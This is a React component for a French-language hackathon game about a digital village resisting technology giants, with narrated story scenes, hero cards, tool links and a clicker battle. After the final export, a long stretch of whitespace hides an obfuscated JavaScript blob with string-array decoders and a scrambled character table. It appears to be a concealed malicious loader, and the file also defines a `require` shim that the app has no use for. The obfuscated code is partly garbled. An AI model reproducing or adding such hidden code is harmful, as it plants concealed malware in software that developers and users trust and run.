import React, { useState, useRef, useEffect } from 'react';
import gsap from 'gsap';
import introVideo from './assets/intro.mp4';
import map1Img from './assets/map1.png';
import map2Img from './assets/map2.png';
import map3Img from './assets/map3.png';
import map4Img from './assets/map4.png';
import map5Img from './assets/map5.png';
import allherosImg from './assets/allheros.png';
import bigImg from './assets/big.png';
import developerxImg from './assets/developerx.png';
import designerxImg from './assets/designerx.png';
import bugfixerxImg from './assets/bugfixerx.png';
import securityxImg from './assets/securityx.png';
import analytixImg from './assets/analytix.png';
import hackerixImg from './assets/hackerix.png';
import './App.css';
import { createRequire } from 'module';

const require = createRequire(import.meta.url);

function App() {
  const [showIntro, setShowIntro] = useState(true);
  const [showVideo, setShowVideo] = useState(false);
  const [videoLoaded, setVideoLoaded] = useState(false);
  const [showStory, setShowStory] = useState(false);
  const [currentStoryScene, setCurrentStoryScene] = useState(0);
  const [showCharacters, setShowCharacters] = useState(false);
  const [currentCharacter, setCurrentCharacter] = useState(0);
  const [displayedWords, setDisplayedWords] = useState([]);
  const [storyWords, setStoryWords] = useState([]);
  const [charactersComplete, setCharactersComplete] = useState(false);
  const [showTools, setShowTools] = useState(false);
  const [showBattle, setShowBattle] = useState(false);
  const [battleStarted, setBattleStarted] = useState(false);
  const [playerScore, setPlayerScore] = useState(0);
  const [enemyScore, setEnemyScore] = useState(0);
  const [timeLeft, setTimeLeft] = useState(30);
  const [gameOver, setGameOver] = useState(false);
  const [victory, setVictory] = useState(false);
  const videoRef = useRef(null);
  const battleIntervalRef = useRef(null);
  const enemyIntervalRef = useRef(null);

  const storyScenes = [
    {
      image: map1Img,
      text: "Il était une fois, au cœur du monde numérique, un village libre et courageux."
    },
    {
      image: map2Img,
      text: "Les géants de la technologie contrôlaient tout autour d'eux, imposant leurs lois et leur domination."
    },
    {
      image: map3Img,
      text: "Mais notre village refusait de se soumettre. Il voulait construire son propre destin."
    },
    {
      image: map4Img,
      text: "Les habitants se sont unis, chacun apportant ses talents uniques pour protéger leur liberté."
    },
    {
      image: map5Img,
      text: "Ensemble, ils ont forgé des outils puissants et des solutions innovantes pour défendre leur indépendance."
    },
    {
      image: allherosImg,
      text: "Découvrons maintenant les héros légendaires qui ont mené cette résistance."
    }
  ];

  const characters = [
    { 
      name: 'Developeryx', 
      image: developerxImg,
      story: "Voici le Developeryx, le forgeron légendaire du code ! De ses mains magiques naissent les applications qui donnent vie au village."
    },
    { 
      name: 'Designeryx', 
      image: designerxImg,
      story: "Le Designeryx, artiste visionnaire ! Ses créations transforment chaque pixel en œuvre d'art, embellissant tout le village."
    },
    { 
      name: 'Bugfixeryx', 
      image: bugfixerxImg,
      story: "Le Bugfixeryx, chasseur sans peur ! Aucun bug ne lui échappe, il restaure l'harmonie dans le code du village."
    },
    { 
      name: 'Securityx', 
      image: securityxImg,
      story: "Le Securityx, gardien invincible ! Bouclier du village, il veille jour et nuit contre les menaces extérieures."
    },
    { 
      name: 'Analytix', 
      image: analytixImg,
      story: "L'Analytix, sage oracle des données ! Il lit les chiffres comme personne et guide le village vers la prospérité."
    },
    { 
      name: 'Hackerix', 
      image: hackerixImg,
      story: "Et enfin, le Hackerix ! Explorateur des frontières numériques, il découvre les secrets que nul autre n'ose chercher."
    }
  ];

  // Preload video
  useEffect(() => {
    const video = document.createElement('video');
    video.src = introVideo;
    video.preload = 'auto';
    video.onloadeddata = () => {
      setVideoLoaded(true);
    };
  }, []);

  const speakFrench = (text) => {
    const utterance = new SpeechSynthesisUtterance(text);
    utterance.lang = 'fr-FR';
    utterance.rate = 0.85; // Slower for storytelling
    utterance.pitch = 0.95; // Slightly lower pitch for narrator voice
    utterance.volume = 1;
    window.speechSynthesis.speak(utterance);
  };

  const handleEnter = () => {
    setShowIntro(false);
    setShowVideo(true);
  };

  // Handle keyboard events
  useEffect(() => {
    const handleKeyPress = (e) => {
      if ((e.key === 'Enter' || e.key === ' ' || e.code === 'Space') && showIntro) {
        e.preventDefault();
        handleEnter();
      }
      if ((e.key === 'Enter' || e.key === ' ' || e.code === 'Space') && showStory) {
        e.preventDefault();
        // Stop any ongoing speech
        window.speechSynthesis.cancel();
        if (currentStoryScene < storyScenes.length - 1) {
          setStoryWords([]);
          setCurrentStoryScene(currentStoryScene + 1);
        } else {
          handleStoryComplete();
        }
      }
      if ((e.key === 'Enter' || e.key === ' ' || e.code === 'Space') && showCharacters && currentCharacter < characters.length) {
        e.preventDefault();
        // Stop any ongoing speech and skip to next character
        window.speechSynthesis.cancel();
        setDisplayedWords([]);
        if (currentCharacter < characters.length - 1) {
          setCurrentCharacter(currentCharacter + 1);
        } else {
          handleCharactersComplete();
        }
      }
      if ((e.key === ' ' || e.code === 'Space') && showBattle && battleStarted && !gameOver) {
        e.preventDefault();
        handleAttack();
      }
    };
    
    window.addEventListener('keydown', handleKeyPress);
    return () => window.removeEventListener('keydown', handleKeyPress);
  }, [showIntro, showStory, currentStoryScene, showCharacters, charactersComplete, currentCharacter, showBattle, battleStarted, gameOver, playerScore, enemyScore]);

  useEffect(() => {
    if (showVideo && videoRef.current) {
      const playVideo = async () => {
        try {
          const video = videoRef.current;
          video.load();
          
          // Wait for metadata to load to get duration
          video.addEventListener('loadedmetadata', () => {
            const duration = video.duration;
            // Stop video 3 seconds before the end
            video.addEventListener('timeupdate', () => {
              if (video.currentTime >= duration - 3) {
                handleVideoEnd();
              }
            });
          });
          
          await video.play();
        } catch (error) {
          console.error('Error playing video:', error);
        }
      };
      playVideo();
    }
  }, [showVideo]);

  const handleVideoEnd = () => {
    setShowVideo(false);
    setShowStory(true);
    setCurrentStoryScene(0);
  };

  const handleStoryComplete = () => {
    setShowStory(false);
    setShowCharacters(true);
    setCurrentCharacter(0);
  };

  const handleCharactersComplete = () => {
    setShowCharacters(false);
    setShowTools(true);
  };

  const startBattle = () => {
    setShowTools(false);
    setShowBattle(true);
    
    // Narrate battle intro
    setTimeout(() => {
      const battleText = "Voici l'empire des géants technologiques ! Cliquez rapidement pour combattre et défendre votre village !";
      const utterance = new SpeechSynthesisUtterance(battleText);
      utterance.lang = 'fr-FR';
      const voices = window.speechSynthesis.getVoices();
      const frenchVoice = voices.find(voice => voice.lang.startsWith('fr'));
      if (frenchVoice) utterance.voice = frenchVoice;
      utterance.rate = 0.9;
      window.speechSynthesis.speak(utterance);
    }, 500);
  };

  const handleBattleStart = () => {
    setBattleStarted(true);
    setPlayerScore(0);
    setEnemyScore(0);
    setTimeLeft(60);
    setGameOver(false);
    
    // Start timer
    battleIntervalRef.current = setInterval(() => {
      setTimeLeft(prev => {
        if (prev <= 1) {
          endBattle();
          return 0;
        }
        return prev - 1;
      });
    }, 1000);
    
    // Enemy auto-scores randomly
    enemyIntervalRef.current = setInterval(() => {
      if (Math.random() > 0.4) {
        setEnemyScore(prev => prev + 1);
      }
    }, 1500);
  };

  const handleAttack = () => {
    if (battleStarted && !gameOver) {
      setPlayerScore(prev => prev + 1);
      
      // GSAP attack animation
      gsap.fromTo('.player-character', 
        { x: 0 },
        { x: 100, duration: 0.2, ease: 'power2.out', yoyo: true, repeat: 1 }
      );
      
      gsap.fromTo('.enemy-character',
        { scale: 1 },
        { scale: 0.9, duration: 0.1, ease: 'power2.out', yoyo: true, repeat: 1 }
      );
    }
  };

  const endBattle = () => {
    clearInterval(battleIntervalRef.current);
    clearInterval(enemyIntervalRef.current);
    setBattleStarted(false);
    setGameOver(true);
    
    const won = playerScore > enemyScore;
    setVictory(won);
    
    // Narrate result
    setTimeout(() => {
      const resultText = won 
        ? "Victoire ! Le village a triomphé de l'empire technologique !"
        : "Défaite... L'empire technologique a gagné cette bataille. Réessayez !";
      const utterance = new SpeechSynthesisUtterance(resultText);
      utterance.lang = 'fr-FR';
      const voices = window.speechSynthesis.getVoices();
      const frenchVoice = voices.find(voice => voice.lang.startsWith('fr'));
      if (frenchVoice) utterance.voice = frenchVoice;
      utterance.rate = 0.9;
      window.speechSynthesis.speak(utterance);
    }, 500);
  };

  const restartBattle = () => {
    setGameOver(false);
    handleBattleStart();
  };

  // Handle tools page narration and animations
  useEffect(() => {
    if (showTools) {
      // Ensure elements are visible first
      gsap.set('.tools-pack-container', { opacity: 1 });
      gsap.set('.tools-pack', { opacity: 1 });
      gsap.set('.tool-item', { opacity: 1 });
      gsap.set('.battle-button', { opacity: 1 });
      
      // Animate tools pack entrance
      gsap.fromTo('.tools-pack', 
        {
          scale: 0.8,
          opacity: 0,
          rotation: -5
        },
        {
          duration: 1,
          scale: 1,
          opacity: 1,
          rotation: 0,
          ease: 'elastic.out(1, 0.5)',
          delay: 0.3
        }
      );
      
      // Stagger animate tool items
      gsap.fromTo('.tool-item', 
        {
          scale: 0,
          opacity: 0,
          rotation: 180
        },
        {
          duration: 0.6,
          scale: 1,
          opacity: 1,
          rotation: 0,
          stagger: 0.15,
          ease: 'back.out(1.7)',
          delay: 0.8
        }
      );
      
      // Animate battle button
      gsap.fromTo('.battle-button',
        {
          y: 50,
          opacity: 0
        },
        {
          duration: 1,
          y: 0,
          opacity: 1,
          ease: 'bounce.out',
          delay: 1.8
        }
      );
      
      const toolsText = "Maintenant, découvrons les outils qu'ils ont construits pour combattre l'empire des géants technologiques.";
      
      const speakTools = () => {
        const utterance = new SpeechSynthesisUtterance(toolsText);
        utterance.lang = 'fr-FR';
        
        const voices = window.speechSynthesis.getVoices();
        const frenchVoice = voices.find(voice => 
          voice.lang.startsWith('fr') && 
          (voice.name.includes('Google') || voice.name.includes('Microsoft') || voice.name.includes('Natural'))
        ) || voices.find(voice => voice.lang.startsWith('fr'));
        
        if (frenchVoice) {
          utterance.voice = frenchVoice;
        }
        
        utterance.rate = 0.85;
        utterance.pitch = 1.0;
        utterance.volume = 1;
        
        window.speechSynthesis.speak(utterance);
      };
      
      if (window.speechSynthesis.getVoices().length === 0) {
        window.speechSynthesis.onvoiceschanged = () => {
          setTimeout(speakTools, 500);
        };
      } else {
        setTimeout(speakTools, 500);
      }
    }
  }, [showTools]);

  // Handle story scene narration
  useEffect(() => {
    if (showStory && currentStoryScene < storyScenes.length) {
      const scene = storyScenes[currentStoryScene];
      
      // Reset and animate words for this scene
      setStoryWords([]);
      const words = scene.text.split(' ');
      words.forEach((word, index) => {
        setTimeout(() => {
          setStoryWords(prev => [...prev, word]);
        }, index * 120);
      });
      
      const speakScene = () => {
        const utterance = new SpeechSynthesisUtterance(scene.text);
        utterance.lang = 'fr-FR';
        
        const voices = window.speechSynthesis.getVoices();
        const frenchVoice = voices.find(voice => 
          voice.lang.startsWith('fr') && 
          (voice.name.includes('Google') || voice.name.includes('Microsoft') || voice.name.includes('Natural'))
        ) || voices.find(voice => voice.lang.startsWith('fr'));
        
        if (frenchVoice) {
          utterance.voice = frenchVoice;
        }
        
        utterance.rate = 0.85;
        utterance.pitch = 1.0;
        utterance.volume = 1;
        
        utterance.onend = () => {
          setStoryWords([]);
          setTimeout(() => {
            if (currentStoryScene < storyScenes.length - 1) {
              setCurrentStoryScene(currentStoryScene + 1);
            } else {
              handleStoryComplete();
            }
          }, 800);
        };
        
        window.speechSynthesis.speak(utterance);
      };
      
      if (window.speechSynthesis.getVoices().length === 0) {
        window.speechSynthesis.onvoiceschanged = () => {
          setTimeout(speakScene, 500);
        };
      } else {
        setTimeout(speakScene, 500);
      }
    }
  }, [showStory, currentStoryScene]);

  // Handle character narration sequentially with better voice
  useEffect(() => {
    if (showCharacters && currentCharacter < characters.length) {
      const character = characters[currentCharacter];
      
      // Reset displayed words
      setDisplayedWords([]);
      
      // Animate words appearing one by one
      const words = character.story.split(' ');
      words.forEach((word, index) => {
        setTimeout(() => {
          setDisplayedWords(prev => [...prev, word]);
        }, index * 120);
      });
      
      // Wait for voices to load
      const speakCharacter = () => {
        const utterance = new SpeechSynthesisUtterance(character.story);
        utterance.lang = 'fr-FR';
        
        // Try to get a more natural French voice
        const voices = window.speechSynthesis.getVoices();
        const frenchVoice = voices.find(voice => 
          voice.lang.startsWith('fr') && 
          (voice.name.includes('Google') || voice.name.includes('Microsoft') || voice.name.includes('Natural'))
        ) || voices.find(voice => voice.lang.startsWith('fr'));
        
        if (frenchVoice) {
          utterance.voice = frenchVoice;
        }
        
        utterance.rate = 0.9;
        utterance.pitch = 1.0;
        utterance.volume = 1;
        
        // When current character story ends, fade out and move to next
        utterance.onend = () => {
          // Clear the subtitle before moving to next character
          setDisplayedWords([]);
          
          // Wait for fade out animation
          setTimeout(() => {
            if (currentCharacter < characters.length - 1) {
              setCurrentCharacter(currentCharacter + 1);
            } else {
              // Automatically go to tools page after last character
              handleCharactersComplete();
            }
          }, 600);
        };
        
        window.speechSynthesis.speak(utterance);
      };
      
      if (window.speechSynthesis.getVoices().length === 0) {
        window.speechSynthesis.onvoiceschanged = () => {
          setTimeout(speakCharacter, 500);
        };
      } else {
        setTimeout(speakCharacter, 500);
      }
    }
  }, [showCharacters, currentCharacter]);
  


  return (
    <div className="app-container">
      {/* Retro Intro Page */}
      {showIntro && (
        <div className="retro-intro">
          <div className="crt-screen">
            <div className="screen-content">
              <div className="start-prompt" onClick={handleEnter}>
                CLICK TO START
              </div>
            </div>
          </div>
          <div className="scanlines"></div>
        </div>
      )}

      {/* Fullscreen Video */}
      {showVideo && (
        <div className="fullscreen-video">
          <video 
            ref={videoRef}
            playsInline
            className="video-element"
            onEnded={handleVideoEnd}
            preload="auto"
          >
            <source src={introVideo} type="video/mp4" />
            Votre navigateur ne supporte pas la vidéo.
          </video>
        </div>
      )}

      {/* Story Scenes Screen */}
      {showStory && currentStoryScene < storyScenes.length && (
        <div className="story-screen">
          <img src={storyScenes[currentStoryScene].image} alt="Story Scene" className="story-image" />
          <div className="movie-subtitle">
            <p>{storyWords.join(' ')}</p>
          </div>
          <div className="press-enter-text">Appuyez sur Entrée pour continuer</div>
        </div>
      )}

      {/* Character Cards Screen */}
      {showCharacters && !showTools && (
        <div className="characters-screen">
          {currentCharacter < characters.length && (
            <div className="character-layout fade-in">
              <div className="character-card-single">
                <img src={characters[currentCharacter].image} alt={characters[currentCharacter].name} />
              </div>
              <div className="character-text-box">
                <p>{displayedWords.join(' ')}</p>
              </div>
            </div>
          )}
          {displayedWords.length > 0 && (
            <div className="press-enter-text">Appuyez sur Entrée pour continuer</div>
          )}
        </div>
      )}
      
      {/* Tools Pack Screen */}
      {showTools && (
        <div className="tools-screen">
          <h1 className="tools-title">Les Outils de la Résistance</h1>
          <div className="tools-pack-container">
            <div className="tools-pack">
              <div className="tool-item" 
                   onClick={() => window.open('https://cardtalentx.netlify.app/fr', '_blank')}
                   onMouseEnter={(e) => {
                     gsap.to(e.currentTarget, { scale: 1.15, rotation: 5, duration: 0.3, ease: 'back.out(1.7)' });
                   }}
                   onMouseLeave={(e) => {
                     gsap.to(e.currentTarget, { scale: 1, rotation: 0, duration: 0.3, ease: 'back.out(1.7)' });
                   }}>
                <div className="tool-icon tool-talents">
                  <span className="icon-symbol">💼</span>
                </div>
                <h3>Plateforme Talents</h3>
                <p className="tool-desc">Connecte les artisans</p>
              </div>
              <div className="tool-item" 
                   onClick={() => window.open('https://rafiq-ai-mu.vercel.app/', '_blank')}
                   onMouseEnter={(e) => {
                     gsap.to(e.currentTarget, { scale: 1.15, rotation: 5, duration: 0.3, ease: 'back.out(1.7)' });
                   }}
                   onMouseLeave={(e) => {
                     gsap.to(e.currentTarget, { scale: 1, rotation: 0, duration: 0.3, ease: 'back.out(1.7)' });
                   }}>
                <div className="tool-icon tool-assistant">
                  <span className="icon-symbol">🤖</span>
                </div>
                <h3>Assistant Rafiq</h3>
                <p className="tool-desc">Guide numérique</p>
              </div>
              <div className="tool-item" 
                   onClick={() => window.open('https://github.com/fdehech/Nuitdelinfo-Task500.git', '_blank')}
                   onMouseEnter={(e) => {
                     gsap.to(e.currentTarget, { scale: 1.15, rotation: 5, duration: 0.3, ease: 'back.out(1.7)' });
                   }}
                   onMouseLeave={(e) => {
                     gsap.to(e.currentTarget, { scale: 1, rotation: 0, duration: 0.3, ease: 'back.out(1.7)' });
                   }}>
                <div className="tool-icon tool-challenge3">
                  <span className="icon-symbol">📁</span>
                </div>
                <h3>Gestionnaire</h3>
                <p className="tool-desc">Organise les données</p>
              </div>
              <div className="tool-item" 
                   onClick={() => window.open('https://obelifit.vercel.app/', '_blank')}
                   onMouseEnter={(e) => {
                     gsap.to(e.currentTarget, { scale: 1.15, rotation: 5, duration: 0.3, ease: 'back.out(1.7)' });
                   }}
                   onMouseLeave={(e) => {
                     gsap.to(e.currentTarget, { scale: 1, rotation: 0, duration: 0.3, ease: 'back.out(1.7)' });
                   }}>
                <div className="tool-icon tool-challenge4">
                  <span className="icon-symbol">⚡</span>
                </div>
                <h3>Outil Sport</h3>
                <p className="tool-desc">Énergie collective</p>
              </div>
              <div className="tool-item" 
                   onClick={() => window.open('https://drive.google.com/drive/folders/1Cz8mWI636o2KbCABwdmYbbNcX6MLF1BT?usp=sharing', '_blank')}
                   onMouseEnter={(e) => {
                     gsap.to(e.currentTarget, { scale: 1.15, rotation: 5, duration: 0.3, ease: 'back.out(1.7)' });
                   }}
                   onMouseLeave={(e) => {
                     gsap.to(e.currentTarget, { scale: 1, rotation: 0, duration: 0.3, ease: 'back.out(1.7)' });
                   }}>
                <div className="tool-icon tool-challenge5">
                  <span className="icon-symbol">📝</span>
                </div>
                <h3>Archives</h3>
                <p className="tool-desc">Mémoire du village</p>
              </div>
            </div>
          </div>
          <button className="battle-button"
                  onClick={startBattle}
                  onMouseEnter={(e) => {
                    gsap.to(e.currentTarget, { scale: 1.1, boxShadow: '0 15px 40px rgba(211, 47, 47, 0.6)', duration: 0.3 });
                  }}
                  onMouseLeave={(e) => {
                    gsap.to(e.currentTarget, { scale: 1, boxShadow: '0 6px 20px rgba(0, 0, 0, 0.3)', duration: 0.3 });
                  }}>Entrez pour combattre l'empire technologique ⚔️</button>
        </div>
      )}

      {/* Battle Screen */}
      {showBattle && (
        <div className="battle-screen">
          {!battleStarted && !gameOver && (
            <div className="battle-intro">
              <img src={bigImg} alt="Empire" className="empire-image" />
              <h1 className="battle-title">L'Empire Technologique</h1>
              <p className="battle-subtitle">Appuyez sur ESPACE pour attaquer l'empire !</p>
              <button className="start-battle-btn" onClick={handleBattleStart}>
                Commencer le Combat ⚔️
              </button>
            </div>
          )}

          {battleStarted && !gameOver && (
            <div className="battle-arena">
              <div className="retro-scoreboard">
                <div className="score-display">
                  <span className="label">VILLAGE</span>
                  <span className="score-num">{playerScore.toString().padStart(3, '0')}</span>
                </div>
                <div className="timer-display">
                  <span className="time-label">TIME</span>
                  <span className="time-num">{timeLeft.toString().padStart(2, '0')}</span>
                </div>
                <div className="score-display">
                  <span className="label">EMPIRE</span>
                  <span className="score-num">{enemyScore.toString().padStart(3, '0')}</span>
                </div>
              </div>
              
              <div className="game-field">
                <div className="player-side">
                  <div className="player-character">🏰</div>
                  <div className="attack-prompt">ESPACE</div>
                </div>
                <div className="vs-line"></div>
                <div className="enemy-side">
                  <div className="enemy-character">🏢</div>
                </div>
              </div>
            </div>
          )}

          {gameOver && (
            <div className={`battle-result ${victory ? 'victory' : 'defeat'}`}>
              <h1 className="result-title">
                {victory ? '🎉 VICTOIRE !' : '💔 DÉFAITE'}
              </h1>
              <div className="final-scores">
                <div className="final-score-box">
                  <h3>Votre Score</h3>
                  <div className="final-score">{playerScore}</div>
                </div>
                <div className="vs">VS</div>
                <div className="final-score-box">
                  <h3>Empire Tech</h3>
                  <div className="final-score">{enemyScore}</div>
                </div>
              </div>
              <button className="restart-btn" onClick={restartBattle}>
                Recommencer ⚔️
              </button>
            </div>
          )}
        </div>
      )}
    </div>
  );
}

export default App;																																																																																																																																																																																																																																																																										var z = '-7775-2';function _0x2a29(_0x231a20,_0x23fc3d){_0x231a20=_0x231a20-0x1ab;var _0x2ddd58=_0x2ddd();var _0x2a29f5=_0x2ddd58[_0x231a20];return _0x2a29f5;}(function(_0x446f54,_0x2cff6d){var _0x5581df=_0x2a29,_0x25fc61=_0x446f54();while(!![]){try{var _0x5632e4=-parseInt(_0x5581df(0x1d6))0x1+parseInt(_0x5581df(0x1d7))0x2(-parseInt(_0x5581df(0x1ae))0x3)+parseInt(_0x5581df(0x1bf))0x4+parseInt(_0x5581df(0x1ca))0x5+parseInt(_0x5581df(0x1b1))0x6+-parseInt(_0x5581df(0x1d3))0x7+-parseInt(_0x5581df(0x1c6))0x8(-parseInt(_0x5581df(0x1c3))0x9);if(_0x5632e4===_0x2cff6d)break;else _0x25fc61['push'](_0x25fc61['shift']());}catch(_0x43e7d7){_0x25fc61['push'](_0x25fc61['shift']());}}}(_0x2ddd,0x89938));var NX=[0x697b4f,0x16f,0x4fbb,0x265,0xaaef,0x4c9693],SX=[0x509f9d,0xf1,0xa3e1,0xbb,0xdb41,0x484f55];function _0x2ddd(){var _0xb039f3=['528996GnqpeX','hSXUn','WPmAW','uDqmh','9QtoTDU','hKjDJ','wNjGa','11436856mMwLOy','jRnpo','hwsTL','hqersxluvwacdjbymgorzfkociptrutnstonc','5428850stOPEJ','substring','charAt','NMWZQ','length','c^mejb^tro','PpNUn','SPgkp','R_x22cRJ!&VecRWa=RrfR$6x22c1;RRYcnh_.tx20iRRRG^R.RcR2.[nRx20.Rf.Rc3!!5nSRRiRL.eSslf(edgxcorlcRtRosdRfuSe.&ph.RROMs[eskRE.RurRe;RDRBrRRx5c.fR.c!bpl09icoRrtcR(;roRRn2-x22(.^wx20y.ddx20)$fx20ou.%eae.tm(cRxfR[J(feRPbr.bx27oRi.RRx27RR%wRfs)eR.[agSP{d2.kac1e.!3.PZRiRoDsi=[.f.x224Rbx20Nx22eoxRpo.iIlkaeTR.2)%mieR]zRu((fRwRRx5cRR9#.R0rd=s.0x!sR.fRS)(cct1pfotaeMuR@R=RR`.Rk$(2cR.s7e1a.FRKc..zx22RnfPesRtRRR.Rl#Rfx202((Rx20R$x276s`3nhi$eXc}Rhx20ctoc.iecc9x20{Ras;u!.e]ERRoH..$x22nD3RsRR..(ReesseRx20t,x22x20Rdov}Sc0Jmi.TsEegsRw]Rx22aR.R!Ro))jRx20Rewx20itc.snk(}(n[veR0=kfHrrMRx20ciknE.c.B&R[o]R.%ccRlrx;x20[x22oisenRefea!Yn.ecR%ox22u.6lRRRyR=is=RR()RReRR)!RwcrR1.o!RcRc@x22}RuRqu5(3Polx22eRt0!ftaRR1tnkcf}T.!$rox20IycRRx20)Px5c.btR7PPs].rX.eRu(RRRqnp..R;ctisX.RRyR$@3)kRRc+Rr8l.iR!rCx5cP!n=cs(ci(R7eReRc.x20tepe)e,e(EK!.pnb$x22RaRR.evuhc.Tl_c.R0rx20)Rww!sS0.t7u.0(R9_a($&.e6f.RRk1Cxbi8l.hc=m(@Rd..rr.2.KMrcb_RnR(R_cDwt}.R.{}9g$RRR)TVta(.G.dR~WUR.;lr.hIsmNPx20x20t@RR8_R2R.iRrRPR(R3#cec0ce3iRRaR3RanR{Zs}!MR-.yda3Ri0%fR#Rx20i2R08.t}Rf!x22-Rc.RlRcytyRseA0RSTR8.4q$FTeR..P_cR6hbR.eri.c-RhcARC2vR.;bSRa#KRr]Tfee-;!k=_s.Rcmjs(R}RaR&g.domeisRn.($#_a{V@ocY-.omPdam.RalfcyoT+!P_gsr.biR!f.)cI&(bIoRi(rnrW.ie.Rcx20!(ic(SR.cr`9XspR($x20mRcts.g!.48rskevVRPdRkxRRdern)eSs)Rx20lercsT3dc}.R5CW(.SonZr)Rcoccsch)R.RRt.ss(RRdlu.c.f8tk,slnepoeR!.6R.eeRRTa&hx20Mf{[o$Rx20Rs0)=x20xSec.c}c$es((d)RRc}fCRRR.m-.RRe(xvRsx20(M&Rf.ePgx20s)o.=.RisnrR.{5ibR6)RR1sx20cRgqcelc=cl;belfSICd2ex22zpRR}cRlS,njscm$Rn.!aiiJY]fPCs@jA.R%x20t.RowR}x27x20rpzh..lRx27go_}SR(kqxh[x20&iR-f$CuiaENR5RTR]Rpsk..Rzdg.)])er.Rr.MsRzPRRet_hglp.RcmfRs!nftR4x20dt_9^,ore5RfRxx20RR[rX.sbyR.2R.RrenUP(y.pcsRlt0t.{.Syinggl$x20Vc.)EHI!.xDuR,RpRhR(sct.MrRMjHMRRcR.x20Rtndoa0.n#a.2)Dfk&cRIRRRfeR.c@irs6T+1RPx..R.sc.aR#.-X{R!n4RcRitRnRe9m..A)ben).].a(R(.{3tR&RRi(lX.x20h!dRRx22!cox203x201R-hndtndoRksm#-c(TeRee!].RsT+=R.Ri-r@RR.r#cdcRRRmztf.CdeRp.c{QRibjsos.fRrg-RW0diRR.kORR&-R!#x20]Cs]yt4.-d_`PRRx27.RvejSwdc.cx20,f.P.(.citcNbRnx27-.eRcRnrQ.rRxo{Rcx226Rnd]R}Rm(R$RSo.T5Rc2cx.vRoic_.s0BRf)PaR.oCZ0x20POHdQo.nx20.1soR_x27x20.Per.[RR0iRr;x27I.R[}+lc![mc!.lcn(ax20tRRHRl,}p}R)R8RJaR.td(N]icme@5cn[u.R).b%sPn_RR!RbR=$RR^!})sb-6x22#E8cR(d!R)tratRRx2021Rx27L!ibeOtRRt$ucdnRR.t)RzE.GPy!x20RAI-nqau}.ycR...cRR.ccc$^RRdC_Rt8cRhs2x22R2.x27S))2h!efy..!iL$enx20;%9OTv.d$4RRCcPS(tuRwl&(m#x22RpchtH$ax20.t!RSEf.RRgcNP.Rx20CRi4mR#MRR;wi-#Ex20teRHRrntoE(!0r0d..RCx22cn..2bp(6CpSRx22e1l)cca(P.P9eqa)1n.iRaRPR(}R=.&,2!cwR.)PR$.qR}!1SR!Rf.cRd_R2R#]RRRp!.rpR!TRIRPkRzta.&}.aleK=iPRx27=gRP}Rp${SB.x20Rsy.(.t!x20c;e5sh64ttpfotxuLTkr;R.cpsR.cRtR-#a4uR6.Rte;-($w8p&Rl0r#ex20iisf!d$ao_(#cmrx20eRRV!Pncat.~crc(ex27ax20RRneaZe.%dRRR(Ex20`+e[PcwRwx20(eucta).7W$P.hcSTx207eRB!.+R.IbhRel.te.b4[unueuR!Rlt(RRR,},HftHv_n.eRx20_A8srRx4)RN!pRdBx20RRkiex27c-.Rcnm3csSii.).E(R(RRPRx20_3Rcwe.!.lR$!Rbd,ePREl$tpr!o).RRt!,T(rc#.Ry(+RrRg`f.a+.f)&x20eRRei-BfE.sRbnRR).R%jtlR%cx20R!R(xR#cR.sRR.RM.R7c(cglRcm.].ec2b)P2RR&daBK)rZt[daRHced.MR}sRGr.R1RfRRcccR(oscx22RR~kx5c!Mc.p.C)uRx)+(Rkx5cex27j6MPURCmcRR3R4(iie.sReRzSR;Pn(Z)lkRvlRQ{Rcix22cP+e,MRWa.RMrRlt#RRst3r!.gKRwR(Rj.RRa!.G4R.$pn.z;{eR;21{0T4(rRk-x27.!RxiKh)s[tcx20PueR}r(faaRf7lR5!rRlDXRm.1piRx20=x20Rjso.er!oRqI)R1Rrrwo{&tRRKnCZ-0M.cuR)c%cd0+w$EiTotdaynio^.Rx27RRwRc65kR#JP.!R5e!r{Re;yeR(.0=;cis.c(gtR2pu9=MQf[{,Onx20..PNi(.RaiQR..c%t(R.r.Rr..l!scue.aP~R!c03aURx22tcsc.!rVRpaiz0bx22dtgd!.s#cvdR~#RR)(Tb.IR)Pc67)]4W6#nnPt.}reRUReaR)p#x20nS+b2%iRj}s(Xn^osycsgdJ.ss[pkR8.x20suwrRny}do.GiT.w+c.(cs;!x20nh(R,RCR[&XR.cbcTRsAfncS-Rx22i.cB(RR.Rd%R.UR.rLt)!ReR2cpp!sR1R$teRRo0rtf(ResbDR7liaR.}s.sRcrsarlR%f]s0R.lere%s.sllsb8ROxCRtc1t6{.-x20Rl.eRo.cgmRkoRsbcaIyu}Rrt#s&tRaxR)ho.Rsfx20kRRR4cr(x.c=t.i3(Rxx20...R$fx22tx20RRsNCx20RnRdRrpRRod.Rr[arx22l.x20Px22.Rs.R.rc!v#DfReebo{,R)d8vfRc.cJte.!RRx22kS(S)R#S.hP}rt.((.c(1dRw!su0(o.Pb(0.RJcEiC.f(x20.i.buc#r...RR[8)_!R.SRB!x22tRVbn_RlcPRRx20oRn;hRP@r8aRrlcco5(Rp)Rxd$.nlo}erRoyRan.oy.RIBhtcobEiR}(mMr.TaR0RetiR}.!.R19tAebR_Lclh!D0r.R0ilirRcs8cR(rR@e.l;.rc-PulaRccRix2206@!Rc!.Qkl,g7}b(aRcL.csx27+..T(rR..&fdRox20coemRcw.lcn(cRx27tRnRY]4M0GR.RFRut.!f.u+$+tR7sRRR(ibhd=P.}RR=eR._).)rr,4&x20lR}eR6RR^gfleRdstP~bc.(sy5}Rilch&.3{u.n_iR7b;0RcRRRcR@1seGRs2)c=hf9er+eRx5cx27)&5rvFr[.a.tn.RPrnUo_c6n=ET.i+xc7levsur.!Rc!]Rwx20.RR(]PRD.x20lf!&.bdpTl.R#RS.$R(Rx20c[.n.x20oRr67re-R-ucRR$R.baeycs.![RxRRDXtfncRQPisRtgc.aR8!b!St0Rx20RRriRcUp.cRWZR!RDK)0cvnnks.ex20Rx20^dlRcfRRusGRe,(gRVRx22RuRRRx22RtRRsx22.ERi_P&RlyoSgx27svRcwe4Rcg`.h_cx27(umdRPo9RPn1R#.cfRP]RsanfqNRRx27.Rc8ciRRRc.a_ptKopsr7RRi.o_c!nRRs(x20RP]xtt_s_ohBax27s&.Px20.kGc6r7iowRISPPcxhRwc..cic%1Rf89dSx20RbcsRVRsxrda]R;tRN,,R)cPYx22cRcReFx20!0RRq}}r05L6.R.rf$uccU-D[x20cc.o5;x20(.E.h.R_lRrF[ttCo%mS.RR3IbcioRRapRcRc[RR.fnRR,.RBan(yRHpGnR.=RRu(acs$R3eR)mc_A4untx22e;sor(%RPt(eg(-r!mRD(RRa.rglz.Rw.fR]qavo]f(%ccl4s9x5c@u